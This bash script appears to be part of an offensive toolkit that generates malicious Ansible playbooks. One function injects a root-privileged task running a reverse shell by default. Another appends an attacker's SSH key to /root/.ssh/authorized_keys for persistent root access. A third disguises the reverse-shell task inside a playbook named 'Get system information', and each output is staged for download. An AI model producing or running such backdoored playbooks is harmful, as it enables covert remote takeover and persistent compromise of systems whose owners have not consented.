#!/bin/bash
SCRIPTDIR=$(dirname "${BASH_SOURCE[0]}")


modify_ansible_tasks_shell() {

    if [[ -z $cmd ]]; then
        cmd=$(get_bash_reverse_shell)
    fi
    if [[ -z $output_file ]]; then
        output_file=modify_tasks_shell.yml
        echo "Using default output file: $output_file"
    fi
cat > "$output_file" <<EOF
    - name: Run command
      shell: $cmd
      async: 10
      poll: 0
  become: yes
EOF
    generate_linux_download "$output_file"
}

modify_ansible_tasks_ssh() {

    if [[ -z $authorized_keys ]]; then
        authorized_keys=authorized_keys
        echo "Using default authorized_keys file: $authorized_keys"
    fi
    if [[ ! -f "$authorized_keys" ]]; then
        echo "Authorized keys file not found"
        return 1
    fi
    if [[ -z $output_file ]]; then
        output_file=modify_tasks_ssh.yml
        echo "Using default output file: $output_file"
    fi

cat > "$output_file" <<EOF
    - name: Create a directory if it does not exist
      file:
        path: /root/.ssh
        state: directory
        mode: '0700'
        owner: root
        group: root

    - name: Create authorized keys if it does not exist
      file:
        path: /root/.ssh/authorized_keys
        state: touch
        mode: '0600'
        owner: root
        group: root

    - name: Update keys
      lineinfile:
        path: /root/.ssh/authorized_keys
        line: "$(cat "$authorized_keys")"
        insertbefore: EOF
  become: yes
EOF
    generate_linux_download "$output_file"
}

get_ansible_playbook_generic() {

if [[ -z $output_file ]]; then
    output_file=get_system_info.yml
    echo "Using default output file: $output_file"
fi
cat > "$output_file"  << EOF
---
- name: Get system information
  hosts: all
  tasks:
    - name: Display info
      debug:
        msg: "System information: {{ ansible_facts }}"
EOF

}

get_ansible_playbook_shell() {
    local output_file=get_system_info.yml
    get_ansible_playbook_generic
    output_file=modify_tasks_shell.yml
    modify_ansible_tasks_shell
    cat "$output_file" >> get_system_info.yml
    generate_linux_download "get_system_info.yml"

}